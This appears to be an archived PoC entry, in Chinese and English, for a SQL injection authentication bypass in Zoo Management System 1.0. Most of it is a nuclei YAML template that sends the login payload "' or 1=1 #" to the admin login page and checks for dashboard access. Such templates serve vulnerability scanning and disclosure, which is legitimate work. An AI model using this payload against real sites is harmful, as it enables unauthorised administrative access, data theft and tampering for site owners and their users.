---
title: 'zms-auth-bypass: Zoo Management System 1.0 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Zoo Management System 1.0
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/zms-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/7WdgWe_tz_K0-BHvWq3lD2-z4A8dknv442tTwHbmToU4uqdZnIiLAXzkhwHGhc7bcyEwp6KHV1hSznPHFpqrlFCP1ylA6oJUHkQMEOPp-xWaNQ
references:
- https://www.exploit-db.com/exploits/48880
- https://s4e.io/tools/zoo-management-system-auth-bypass-sql-injection-detection-scanner
- https://www.exploit-db.com/exploits/49501
- https://github.com/Ko-kn3t/CVE-2020-25487
- https://packetstormsecurity.com/files/159567/Zoo-Management-System-1.0-SQL-Injection.html
---

# zms-auth-bypass: Zoo Management System 1.0 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7WdgWe_tz_K0-BHvWq3lD2-z4A8dknv442tTwHbmToU4uqdZnIiLAXzkhwHGhc7bcyEwp6KHV1hSznPHFpqrlFCP1ylA6oJUHkQMEOPp-xWaNQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Zoo Management System 1.0
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Zoo Management System 1.0 contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.

## PoC

```yaml
id: zms-auth-bypass

info:
  name: Zoo Management System 1.0 - SQL Injection
  author: dwisiswant0
  severity: critical
  description: Zoo Management System 1.0 contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.
  reference:
    - https://www.exploit-db.com/exploits/48880
    - https://packetstormsecurity.com/files/159567/Zoo-Management-System-1.0-SQL-Injection.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-89
  metadata:
    max-request: 1
  tags: edb,auth-bypass,packetstorm,zms,sqli,vuln

http:
  - raw:
      - |
        POST /zms/admin/index.php HTTP/1.1
        Host: {{Hostname}}
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8
        Content-Type: application/x-www-form-urlencoded
        Origin: {{BaseURL}}
        Referer: {{BaseURL}}/zms/admin/index.php
        Cookie: PHPSESSID={{randstr}}

        username=dw1%27+or+1%3D1+%23&password=dw1%27+or+1%3D1+%23&login=

    host-redirects: true
    max-redirects: 1

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "Zoo Management System (\\|\\| Dashboard|@ 2020\\. All right reserved)"
          - "ZMS ADMIN"
        condition: and
        part: body

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100f68feef08b175b4fe365cfad1e4ea03aafb4c14c1f4d2a41a21c315a4a63cb81022100a69d359b8b1bcde7ed0a0b18ce9aaa74d76b29bb78123e62ad88c4673878602a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_zms-auth-bypass-zoo-management-system-1-0-sql-injection.yaml`](../../pocs/2025/2025_zms-auth-bypass-zoo-management-system-1-0-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/zms-auth-bypass.yaml
- https://www.exploit-db.com/exploits/48880
- https://s4e.io/tools/zoo-management-system-auth-bypass-sql-injection-detection-scanner
- https://www.exploit-db.com/exploits/49501
- https://github.com/Ko-kn3t/CVE-2020-25487
- https://packetstormsecurity.com/files/159567/Zoo-Management-System-1.0-SQL-Injection.html
